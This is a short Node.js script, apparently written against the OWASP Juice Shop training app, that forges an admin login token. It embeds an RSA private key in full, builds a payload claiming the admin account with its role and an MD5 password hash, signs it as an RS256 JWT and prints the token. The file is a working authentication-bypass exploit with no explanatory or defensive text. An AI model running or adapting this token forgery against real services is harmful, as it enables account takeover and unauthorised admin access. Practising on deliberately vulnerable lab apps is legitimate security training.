const crypto = require('crypto');

const privateKey = '-----BEGIN RSA PRIVATE KEY-----\r\nMIICXAIBAAKBgQDNwqLEe9wgTXCbC7+RPdDbBbeqjdbs4kOPOIGzqLpXvJXlxxW8iMz0EaM4BKUqYsIa+ndv3NAn2RxCd5ubVdJJcX43zO6Ko0TFEZx/65gY3BE0O6syCEmUP4qbSd6exou/F+WTISzbQ5FBVPVmhnYhG/kpwt/cIxK5iUn5hm+4tQIDAQABAoGBAI+8xiPoOrA+KMnG/T4jJsG6TsHQcDHvJi7o1IKC/hnIXha0atTX5AUkRRce95qSfvKFweXdJXSQ0JMGJyfuXgU6dI0TcseFRfewXAa/ssxAC+iUVR6KUMh1PE2wXLitfeI6JLvVtrBYswm2I7CtY0q8n5AGimHWVXJPLfGV7m0BAkEA+fqFt2LXbLtyg6wZyxMA/cnmt5Nt3U2dAu77MzFJvibANUNHE4HPLZxjGNXN+a6m0K6TD4kDdh5HfUYLWWRBYQJBANK3carmulBwqzcDBjsJ0YrIONBpCAsXxk8idXb8jL9aNIg15Wumm2enqqObahDHB5jnGOLmbasizvSVqypfM9UCQCQl8xIqy+YgURXzXCN+kwUgHinrutZms87Jyi+D8Br8NY0+Nlf+zHvXAomD2W5CsEK7C+8SLBr3k/TsnRWHJuECQHFE9RA2OP8WoaLPuGCyFXaxzICThSRZYluVnWkZtxsBhW2W8z1b8PvWUE7kMy7TnkzeJS2LSnaNHoyxi7IaPQUCQCwWU4U+v4lD7uYBw00Ga/xt+7+UqFPlPVdz1yyr4q24Zxaw0LgmuEvgU5dycq8N7JxjTubX0MIRR+G9fmDBBl8=\r\n-----END RSA PRIVATE KEY-----';

const b64url = (buf) => Buffer.from(buf).toString('base64').replace(/\+/g,'-').replace(/\//g,'_').replace(/=+$/,'');

const now = Math.floor(Date.now()/1000);
const header = { typ: 'JWT', alg: 'RS256' };
const payload = {
  status: 'success',
  data: {
    id: 1, username: '', email: 'admin@juice-sh.op',
    password: '0192023a7bbd73250516f069df18b500', // md5('admin123')
    role: 'admin', deluxeToken: '', lastLoginIp: '0.0.0.0',
    profileImage: '/assets/public/images/uploads/defaultAdmin.png',
    totpSecret: '', isActive: true
  },
  iat: now, exp: now + 6*3600
};

const signingInput = b64url(JSON.stringify(header)) + '.' + b64url(JSON.stringify(payload));
const signature = crypto.createSign('RSA-SHA256').update(signingInput).sign(privateKey);
const token = signingInput + '.' + b64url(signature);
console.log(token);